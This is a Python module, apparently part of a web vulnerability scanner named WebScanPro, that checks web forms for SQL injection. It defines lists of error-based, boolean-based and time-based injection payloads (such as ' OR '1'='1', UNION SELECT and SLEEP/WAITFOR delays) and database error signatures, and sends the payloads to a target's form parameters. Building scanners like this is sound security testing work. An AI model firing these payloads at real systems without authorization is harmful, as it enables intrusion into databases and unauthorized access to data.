"""
WebScanPro - SQL Injection Testing Module
Author: [Your Name]
Date: December 2025

This module tests for SQL Injection vulnerabilities in web applications.

Features:
- Error-based SQL injection detection
- Boolean-based blind SQL injection
- Time-based blind SQL injection
- Tests both GET and POST parameters
- Multiple database detection (MySQL, PostgreSQL, MSSQL, Oracle)
"""

import requests
import time
import re
from urllib.parse import urljoin, urlparse, parse_qs, urlencode


class SQLiScanner:
    """SQL Injection vulnerability scanner."""
    
    # SQL Injection payloads for different detection methods
    ERROR_BASED_PAYLOADS = [
        "'",
        "\"",
        "' OR '1'='1",
        "' OR '1'='1' --",
        "' OR '1'='1' /*",
        "\" OR \"1\"=\"1",
        "admin' --",
        "admin' #",
        "admin'/*",
        "' or 1=1--",
        "' or 1=1#",
        "' or 1=1/*",
        "') or '1'='1--",
        "') or ('1'='1--",
        "1' ORDER BY 1--+",
        "1' ORDER BY 2--+",
        "1' ORDER BY 3--+",
        "1' UNION SELECT NULL--",
        "1' UNION SELECT NULL,NULL--",
        "1' UNION SELECT NULL,NULL,NULL--",
    ]
    
    BOOLEAN_BASED_PAYLOADS = [
        ("' AND '1'='1", "' AND '1'='2"),  # True/False pair
        ("' AND 1=1--", "' AND 1=2--"),
        ("' OR '1'='1", "' AND '1'='2"),
        ("1' AND '1'='1", "1' AND '1'='2"),
    ]
    
    TIME_BASED_PAYLOADS = [
        "' AND SLEEP(5)--",          # MySQL
        "' AND pg_sleep(5)--",       # PostgreSQL
        "'; WAITFOR DELAY '0:0:5'--", # MSSQL
        "' AND DBMS_LOCK.SLEEP(5)--", # Oracle
        "1' AND SLEEP(5)#",
        "1' OR SLEEP(5)#",
    ]
    
    # Common SQL error signatures
    SQL_ERRORS = {
        'MySQL': [
            r"SQL syntax.*MySQL",
            r"Warning.*mysql_.*",
            r"MySQLSyntaxErrorException",
            r"valid MySQL result",
            r"check the manual that corresponds to your MySQL",
        ],
        'PostgreSQL': [
            r"PostgreSQL.*ERROR",
            r"Warning.*\Wpg_.*",
            r"valid PostgreSQL result",
            r"PSQLException",
        ],
        'MSSQL': [
            r"Driver.* SQL[\-\_\ ]*Server",
            r"OLE DB.* SQL Server",
            r"(\W|\A)SQL Server.*Driver",
            r"Warning.*mssql_.*",
            r"SQLServerException",
        ],
        'Oracle': [
            r"\bORA-[0-9][0-9][0-9][0-9]",
            r"Oracle error",
            r"Oracle.*Driver",
            r"Warning.*\Woci_.*",
            r"Warning.*\Wora_.*",
        ],
        'Generic': [
            r"syntax error",
            r"unclosed quotation mark",
            r"quoted string not properly terminated",
        ]
    }
    
    def __init__(self, target_url, timeout=10):
        """
        Initialize the SQL Injection scanner.
        
        Args:
            target_url (str): The base URL of the target
            timeout (int): Request timeout in seconds
        """
        self.target_url = target_url.rstrip('/')
        self.timeout = timeout
        self.vulnerabilities = []
        
        self.session = requests.Session()
        self.session.headers.update({
            'User-Agent': 'WebScanPro/1.0 (Security Scanner)'
        })
    
    def detect_sql_error(self, response_text):
        """
        Detect SQL errors in response text.
        
        Args:
            response_text (str): HTTP response content
            
        Returns:
            tuple: (is_vulnerable, database_type)
        """
        for db_type, error_patterns in self.SQL_ERRORS.items():
            for pattern in error_patterns:
                if re.search(pattern, response_text, re.IGNORECASE):
                    return True, db_type
        return False, None
    
    def test_error_based_sqli(self, url, method='GET', data=None, param_name=None):
        """
        Test for error-based SQL injection.
        
        Args:
            url (str): Target URL
            method (str): HTTP method (GET/POST)
            data (dict): POST data
            param_name (str): Parameter name to test
            
        Returns:
            dict: Vulnerability details if found, None otherwise
        """
        print(f"  [*] Testing error-based SQLi on parameter: {param_name}")
        
        for payload in self.ERROR_BASED_PAYLOADS:
            try:
                if method.upper() == 'GET':
                    # Inject payload into URL parameter
                    test_url = url.replace(f"{param_name}=", f"{param_name}={payload}")
                    response = self.session.get(test_url, timeout=self.timeout)
                else:
                    # Inject payload into POST data
                    test_data = data.copy()
                    test_data[param_name] = payload
                    response = self.session.post(url, data=test_data, timeout=self.timeout)
                
                # Check for SQL errors
                is_vulnerable, db_type = self.detect_sql_error(response.text)
                
                if is_vulnerable:
                    return {
                        'type': 'Error-Based SQL Injection',
                        'severity': 'CRITICAL',
                        'url': url,
                        'parameter': param_name,
                        'method': method,
                        'payload': payload,
                        'database': db_type,
                        'evidence': 'SQL error detected in response'
                    }
                    
            except requests.exceptions.RequestException as e:
                continue
        
        return None
    
    def test_boolean_based_sqli(self, url, method='GET', data=None, param_name=None):
        """
        Test for boolean-based blind SQL injection.
        
        Args:
            url (str): Target URL
            method (str): HTTP method (GET/POST)
            data (dict): POST data
            param_name (str): Parameter name to test
            
        Returns:
            dict: Vulnerability details if found, None otherwise
        """
        print(f"  [*] Testing boolean-based blind SQLi on parameter: {param_name}")
        
        # Get baseline response
        try:
            if method.upper() == 'GET':
                baseline_response = self.session.get(url, timeout=self.timeout)
            else:
                baseline_response = self.session.post(url, data=data, timeout=self.timeout)
            baseline_length = len(baseline_response.text)
        except:
            return None
        
        for true_payload, false_payload in self.BOOLEAN_BASED_PAYLOADS:
            try:
                # Test TRUE condition
                if method.upper() == 'GET':
                    test_url_true = url.replace(f"{param_name}=", f"{param_name}={true_payload}")
                    true_response = self.session.get(test_url_true, timeout=self.timeout)
                else:
                    test_data_true = data.copy()
                    test_data_true[param_name] = true_payload
                    true_response = self.session.post(url, data=test_data_true, timeout=self.timeout)
                
                # Test FALSE condition
                if method.upper() == 'GET':
                    test_url_false = url.replace(f"{param_name}=", f"{param_name}={false_payload}")
                    false_response = self.session.get(test_url_false, timeout=self.timeout)
                else:
                    test_data_false = data.copy()
                    test_data_false[param_name] = false_payload
                    false_response = self.session.post(url, data=test_data_false, timeout=self.timeout)
                
                # Compare response lengths
                true_length = len(true_response.text)
                false_length = len(false_response.text)
                
                # If TRUE and FALSE responses differ significantly, likely vulnerable
                if abs(true_length - false_length) > 100:
                    return {
                        'type': 'Boolean-Based Blind SQL Injection',
                        'severity': 'HIGH',
                        'url': url,
                        'parameter': param_name,
                        'method': method,
                        'payload': f"TRUE: {true_payload}, FALSE: {false_payload}",
                        'evidence': f"Response length differs: TRUE={true_length}, FALSE={false_length}"
                    }
                    
            except requests.exceptions.RequestException:
                continue
        
        return None
    
    def test_time_based_sqli(self, url, method='GET', data=None, param_name=None):
        """
        Test for time-based blind SQL injection.
        
        Args:
            url (str): Target URL
            method (str): HTTP method (GET/POST)
            data (dict): POST data
            param_name (str): Parameter name to test
            
        Returns:
            dict: Vulnerability details if found, None otherwise
        """
        print(f"  [*] Testing time-based blind SQLi on parameter: {param_name}")
        
        for payload in self.TIME_BASED_PAYLOADS:
            try:
                start_time = time.time()
                
                if method.upper() == 'GET':
                    test_url = url.replace(f"{param_name}=", f"{param_name}={payload}")
                    response = self.session.get(test_url, timeout=self.timeout + 6)
                else:
                    test_data = data.copy()
                    test_data[param_name] = payload
                    response = self.session.post(url, data=test_data, timeout=self.timeout + 6)
                
                elapsed_time = time.time() - start_time
                
                # If response takes ~5 seconds (with some tolerance), likely vulnerable
                if 4.5 <= elapsed_time <= 7:
                    return {
                        'type': 'Time-Based Blind SQL Injection',
                        'severity': 'HIGH',
                        'url': url,
                        'parameter': param_name,
                        'method': method,
                        'payload': payload,
                        'evidence': f"Response delayed by {elapsed_time:.2f} seconds (expected ~5s)"
                    }
                    
            except requests.exceptions.Timeout:
                # Timeout might indicate vulnerability, but not conclusive
                continue
            except requests.exceptions.RequestException:
                continue
        
        return None
    
    def test_form(self, form_data):
        """
        Test a single form for SQL injection vulnerabilities.
        
        Args:
            form_data (dict): Form metadata from crawler
        """
        url = form_data['action']
        method = form_data['method'].upper()
        
        print(f"\n[*] Testing form at: {url}")
        print(f"    Method: {method}")
        
        # Prepare form data
        post_data = {}
        for input_field in form_data['inputs']:
            param_name = input_field['name']
            if not param_name:
                continue
            
            # Set default values for form fields
            if input_field['type'] == 'password':
                post_data[param_name] = 'test123'
            elif input_field['type'] == 'email':
                post_data[param_name] = 'test@example.com'
            else:
                post_data[param_name] = 'test'
        
        # Test each parameter
        for input_field in form_data['inputs']:
            param_name = input_field['name']
            if not param_name:
                continue
            
            # Skip CSRF tokens and similar
            if any(skip in param_name.lower() for skip in ['csrf', 'token', 'captcha']):
                continue
            
            # Test error-based SQLi
            vuln = self.test_error_based_sqli(url, method, post_data, param_name)
            if vuln:
                self.vulnerabilities.append(vuln)
                print(f"    [!] VULNERABLE: {vuln['type']}")
                continue
            
            # Test boolean-based SQLi
            vuln = self.test_boolean_based_sqli(url, method, post_data, param_name)
            if vuln:
                self.vulnerabilities.append(vuln)
                print(f"    [!] VULNERABLE: {vuln['type']}")
                continue
            
            # Test time-based SQLi (slower, do last)
            vuln = self.test_time_based_sqli(url, method, post_data, param_name)
            if vuln:
                self.vulnerabilities.append(vuln)
                print(f"    [!] VULNERABLE: {vuln['type']}")
    
    def test_vulnerabilities(self, crawl_results=None):
        """
        Test for SQL Injection vulnerabilities using crawler results.
        
        Args:
            crawl_results (dict): Results from web crawler
            
        Returns:
            list: List of discovered vulnerabilities
        """
        print("\n" + "=" * 60)
        print("SQL INJECTION VULNERABILITY SCANNER")
        print("=" * 60)
        
        if not crawl_results or 'discovered_forms' not in crawl_results:
            print("[!] No crawler results provided. Cannot test forms.")
            return []
        
        forms = crawl_results['discovered_forms']
        
        if not forms:
            print("[!] No forms discovered by crawler. Nothing to test.")
            return []
        
        print(f"[*] Testing {len(forms)} forms for SQL injection vulnerabilities")
        
        for form_data in forms:
            try:
                self.test_form(form_data)
            except Exception as e:
                print(f"[ERROR] Failed to test form: {str(e)}")
                continue
        
        # Print summary
        print("\n" + "=" * 60)
        print("SQL INJECTION SCAN SUMMARY")
        print("=" * 60)
        print(f"[*] Forms tested: {len(forms)}")
        print(f"[*] Vulnerabilities found: {len(self.vulnerabilities)}")
        
        if self.vulnerabilities:
            print("\n[!] CRITICAL: SQL Injection vulnerabilities detected!")
            for idx, vuln in enumerate(self.vulnerabilities, 1):
                print(f"\n  Vulnerability #{idx}:")
                print(f"    Type: {vuln['type']}")
                print(f"    Severity: {vuln['severity']}")
                print(f"    URL: {vuln['url']}")
                print(f"    Parameter: {vuln['parameter']}")
                print(f"    Method: {vuln['method']}")
                print(f"    Payload: {vuln['payload']}")
        else:
            print("\n[✓] No SQL injection vulnerabilities detected")
        
        print("=" * 60)
        
        return self.vulnerabilities


if __name__ == "__main__":
    import sys
    import json
    
    print("SQL Injection Scanner Module - Standalone Test")
    
    if len(sys.argv) < 2:
        print("\nUsage: python sql_inj.py <crawl_results.json>")
        print("Example: python sql_inj.py ../reports/crawl_results.json")
        sys.exit(1)
    
    # Load crawler results
    with open(sys.argv[1], 'r') as f:
        crawl_results = json.load(f)
    
    # Run SQL injection tests
    scanner = SQLiScanner(crawl_results['target'])
    vulnerabilities = scanner.test_vulnerabilities(crawl_results)
    
    # Save results
    output_file = 'reports/sqli_results.json'
    with open(output_file, 'w') as f:
        json.dump(vulnerabilities, f, indent=4)
    print(f"\n[✓] Results saved to {output_file}")
